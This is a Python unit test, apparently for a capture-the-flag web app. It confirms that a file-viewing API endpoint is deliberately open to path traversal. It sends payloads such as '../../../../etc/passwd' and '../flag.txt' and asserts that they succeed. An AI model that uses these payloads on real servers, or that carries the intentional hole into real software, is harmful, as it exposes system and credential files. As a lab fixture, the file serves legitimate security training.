import sys
import os

TEST_FLAG = "CTF{test_lfi_dynamic_778899}"
os.environ["FLAG"] = TEST_FLAG
sys.path.insert(0, os.path.dirname(__file__))

# Ecrit le flag dynamique de test dans flag.txt local pour le test Windows
local_flag = os.path.join(os.path.dirname(__file__), "flag.txt")
with open(local_flag, "w", encoding="utf-8") as f:
    f.write(TEST_FLAG + "\n")

import app

client = app.app.test_client()

r_legit = client.get('/api/view?file=guide_s5.txt').get_json()
assert r_legit.get('success') is True, f"Legitimate doc failed: {r_legit}"
assert 'Semestre 5' in r_legit.get('content', '')

# Test lecture /etc/passwd (local fallback sur Windows)
r_lfi = client.get('/api/view?file=../../../../etc/passwd').get_json()
assert r_lfi.get('success') is True, f"Path traversal passwd failed: {r_lfi}"
assert 'root:' in r_lfi.get('content', '')

# Test Path Traversal vers flag.txt
payload_flag = "../flag.txt" if os.name == "nt" else "../../../../flag.txt"
r_flag = client.get(f'/api/view?file={payload_flag}').get_json()
assert r_flag.get('success') is True, f"Path traversal to flag.txt failed: {r_flag}"
assert TEST_FLAG in r_flag.get('content', ''), f"Expected dynamic flag in {r_flag}"

print("SUCCESS: LFI Path Traversal unit test verified perfectly! Dynamic flag read.")
